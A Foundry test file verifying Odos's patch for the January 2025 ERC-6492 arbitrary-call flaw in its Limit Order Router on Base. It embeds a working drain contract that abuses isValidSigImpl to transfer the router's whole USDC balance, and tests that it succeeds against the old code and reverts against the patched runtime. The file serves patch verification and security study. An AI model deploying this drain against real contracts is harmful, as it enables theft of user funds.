// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Odos Limit Order Router (Jan 2025) ERC-6492 arbitrary call.
//
// The fix (patch/fix.diff) is the change Odos shipped in its redeployed router: the router
// no longer inherits Ambire's UniversalSigValidator (public isValidSigImpl / isValidSig /
// isValidSigWithSideEffects with `create2Factory.call(factoryCalldata)`); EIP-1271 order
// signatures are checked with OpenZeppelin's SignatureChecker.isValidERC1271SignatureNow,
// a staticcall to the order owner. The patched runtime in patch/runtime/ is
// that source compiled with the on-chain contract's exact settings, immutables carried
// over; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code
// the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2025-01-ODOS_exp --match-path test/ODOS_patch.sol -vv

interface IUSDCLike {
    function balanceOf(address) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
}

interface IOdosRouterV1 {
    function isValidSigImpl(address _signer, bytes32 _hash, bytes calldata _signature, bool allowSideEffects)
        external
        returns (bool);
}

interface IOdosLimitOrderRouter {
    struct TokenInfo {
        address tokenAddress;
        uint256 tokenAmount;
    }

    struct LimitOrder {
        TokenInfo input;
        TokenInfo output;
        uint256 expiry;
        uint256 salt;
        uint64 referralCode;
        uint64 referralFee;
        address referralFeeRecipient;
        bool partiallyFillable;
    }

    struct Signature {
        bytes signature;
        uint8 validationMethod; // 0 EIP712, 1 EIP1271, 2 PreSign
    }

    struct LimitOrderContext {
        bytes pathDefinition;
        address odosExecutor;
        uint256 currentAmount;
        address inputReceiver;
        uint256 minSurplus;
        uint256 orderType;
    }

    function owner() external view returns (address);
    function addAllowedFiller(address account) external;
    function getLimitOrderHash(LimitOrder calldata order) external view returns (bytes32);
    function limitOrders(address orderOwner, bytes32 orderHash) external view returns (uint256);
    function fillLimitOrder(LimitOrder calldata order, Signature calldata signature, LimitOrderContext calldata context)
        external
        returns (bytes32 orderHash);
}

address constant ROUTER = 0xB6333E994Fd02a9255E794C177EfBDEB1FE779C7;
IUSDCLike constant USDC = IUSDCLike(0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913);

/// The DeFiHackLabs attack from test/ODOS_exp.sol (the same code as the Playground's
/// synthetic ODOSDrain), in its own contract so it can run against both versions.
contract ODOSDrain {
    bytes32 private constant ERC6492_DETECTION_SUFFIX =
        bytes32(hex"6492649264926492649264926492649264926492649264926492649264926492");

    function run() external {
        uint256 victimUSDCBalance = USDC.balanceOf(ROUTER);
        bytes memory customCalldata = abi.encodeCall(IUSDCLike.transfer, (address(this), victimUSDCBalance));
        bytes memory signature = abi.encodePacked(
            abi.encode(address(USDC), customCalldata, bytes(hex"01")), ERC6492_DETECTION_SUFFIX
        );
        IOdosRouterV1(ROUTER).isValidSigImpl(address(0x04), bytes32(0x0), signature, true);
    }
}

/// Minimal ERC-20 for the functionality test.
contract MockToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

/// A smart-contract wallet that validates ERC-1271 signatures from its EOA key.
contract ERC1271Wallet {
    address public immutable signer;

    constructor(address _signer) {
        signer = _signer;
    }

    function approve(MockToken token, address spender, uint256 amount) external {
        require(msg.sender == signer, "only signer");
        token.approve(spender, amount);
    }

    function isValidSignature(bytes32 hash, bytes calldata sig) external view returns (bytes4) {
        if (sig.length != 65) return 0xffffffff;
        bytes32 r = bytes32(sig[0:32]);
        bytes32 s = bytes32(sig[32:64]);
        uint8 v = uint8(sig[64]);
        return ecrecover(hash, v, r, s) == signer ? bytes4(0x1626ba7e) : bytes4(0xffffffff);
    }
}

/// Stands in for the Odos executor: delivers the swap output to the router.
contract MockExecutor {
    function executePath(bytes calldata pathDefinition, uint256[] memory, address) external payable {
        (MockToken out, uint256 amount) = abi.decode(pathDefinition, (MockToken, uint256));
        out.mint(msg.sender, amount);
    }
}

contract ODOSPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xb6333e994fd02a9255e794c177efbdeb1fe779c7.hex";

    function setUp() public {
        // anvil_state.json records code 0x00 at the identity precompile 0x04, so in the
        // offline fork `address(0x04).code.length == 1` and the router skips the ERC-6492
        // "deploy" branch: the original testExploit passes there without draining anything.
        // On Base, eth_getCode(0x04) at block 25,431,000 is "0x" (as in the Playground
        // bundle). vm.etch refuses precompile addresses, so restore the empty code in the
        // local anvil (its tip is the fork block) before forking.
        vm.rpc("http://127.0.0.1:8548", "anvil_setCode", '["0x0000000000000000000000000000000000000004","0x"]');
        vm.createSelectFork("http://127.0.0.1:8548", 25431001 - 1);
        assertEq(address(0x04).code.length, 0, "0x04 has no code, as on Base");
        vm.label(ROUTER, "OdosLimitOrderRouter");
        vm.label(address(USDC), "USDC");
    }

    function _applyPatch() internal {
        vm.etch(ROUTER, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched router is drained by one isValidSigImpl call.
    function test_vulnerable_exploitDrainsRouterUSDC() public {
        uint256 routerBefore = USDC.balanceOf(ROUTER);
        ODOSDrain drain = new ODOSDrain();
        drain.run();
        emit log_named_decimal_uint("vulnerable: router USDC before", routerBefore, 6);
        emit log_named_decimal_uint("vulnerable: router USDC after", USDC.balanceOf(ROUTER), 6);
        emit log_named_decimal_uint("vulnerable: attacker USDC", USDC.balanceOf(address(drain)), 6);
        assertEq(routerBefore, 15_578_334_373, "fork-block router balance");
        assertEq(USDC.balanceOf(ROUTER), 0, "router drained");
        assertEq(USDC.balanceOf(address(drain)), routerBefore, "attacker got all of it");
    }

    /// The patched router: the same attack reverts and no USDC moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 routerBefore = USDC.balanceOf(ROUTER);
        ODOSDrain drain = new ODOSDrain();
        vm.expectRevert(bytes(""));
        drain.run();
        emit log_named_decimal_uint("patched: router USDC before", routerBefore, 6);
        emit log_named_decimal_uint("patched: router USDC after", USDC.balanceOf(ROUTER), 6);
        emit log_named_decimal_uint("patched: attacker USDC", USDC.balanceOf(address(drain)), 6);
        assertEq(USDC.balanceOf(ROUTER), routerBefore, "router keeps its USDC");
        assertEq(USDC.balanceOf(address(drain)), 0, "attacker gets nothing");
    }

    function _order(MockToken tokenIn, MockToken tokenOut) internal view returns (IOdosLimitOrderRouter.LimitOrder memory o) {
        o.input = IOdosLimitOrderRouter.TokenInfo(address(tokenIn), 100e18);
        o.output = IOdosLimitOrderRouter.TokenInfo(address(tokenOut), 90e18);
        o.expiry = block.timestamp + 1 hours;
        o.salt = 1;
        o.referralFeeRecipient = ROUTER;
    }

    function _sig(uint256 key, address wallet, bytes32 orderHash)
        internal
        pure
        returns (IOdosLimitOrderRouter.Signature memory)
    {
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(key, orderHash);
        return IOdosLimitOrderRouter.Signature(abi.encodePacked(wallet, r, s, v), 1); // 1 = EIP1271
    }

    function _context(MockToken tokenOut, address inputReceiver)
        internal
        returns (IOdosLimitOrderRouter.LimitOrderContext memory)
    {
        return IOdosLimitOrderRouter.LimitOrderContext({
            pathDefinition: abi.encode(tokenOut, uint256(95e18)), // executor delivers 95 for a 90 order
            odosExecutor: address(new MockExecutor()),
            currentAmount: 100e18,
            inputReceiver: inputReceiver,
            minSurplus: 0,
            orderType: 0
        });
    }

    function _tail(bytes memory b) internal pure returns (bytes memory t) {
        t = new bytes(b.length - 20); // the signature after the 20-byte wallet address
        for (uint256 i = 0; i < t.length; i++) t[i] = b[i + 20];
    }

    /// The patch keeps limit orders from smart-contract wallets working: an order signed via
    /// ERC-1271 is filled, the wallet receives its output, and a bad signature is rejected.
    function test_patched_erc1271OrderStillFills() public {
        _applyPatch();
        IOdosLimitOrderRouter router = IOdosLimitOrderRouter(ROUTER);
        (address owner, uint256 ownerKey) = makeAddrAndKey("walletOwner");
        ERC1271Wallet wallet = new ERC1271Wallet(owner);
        MockToken tokenIn = new MockToken();
        MockToken tokenOut = new MockToken();
        address inputReceiver = makeAddr("inputReceiver");

        tokenIn.mint(address(wallet), 100e18);
        vm.prank(owner);
        wallet.approve(tokenIn, ROUTER, 100e18);
        vm.prank(router.owner());
        router.addAllowedFiller(address(this));

        IOdosLimitOrderRouter.LimitOrder memory order = _order(tokenIn, tokenOut);
        bytes32 orderHash = router.getLimitOrderHash(order);
        IOdosLimitOrderRouter.LimitOrderContext memory ctx = _context(tokenOut, inputReceiver);

        // A signature from the wrong key is rejected by the ERC-1271 check.
        (, uint256 otherKey) = makeAddrAndKey("someoneElse");
        IOdosLimitOrderRouter.Signature memory bad = _sig(otherKey, address(wallet), orderHash);
        vm.expectRevert(
            abi.encodeWithSignature(
                "InvalidEip1271Signature(bytes32,address,bytes)", orderHash, address(wallet), _tail(bad.signature)
            )
        );
        router.fillLimitOrder(order, bad, ctx);

        // The wallet owner's signature is accepted and the order fills.
        router.fillLimitOrder(order, _sig(ownerKey, address(wallet), orderHash), ctx);

        assertEq(tokenIn.balanceOf(address(wallet)), 0, "input pulled from the wallet");
        assertEq(tokenIn.balanceOf(inputReceiver), 100e18, "input delivered to the receiver");
        assertEq(tokenOut.balanceOf(address(wallet)), 90e18, "wallet receives the order's output");
        assertEq(tokenOut.balanceOf(ROUTER), 5e18, "surplus stays in the router");
        assertEq(router.limitOrders(address(wallet), orderHash), 100e18, "order recorded as filled");
    }
}
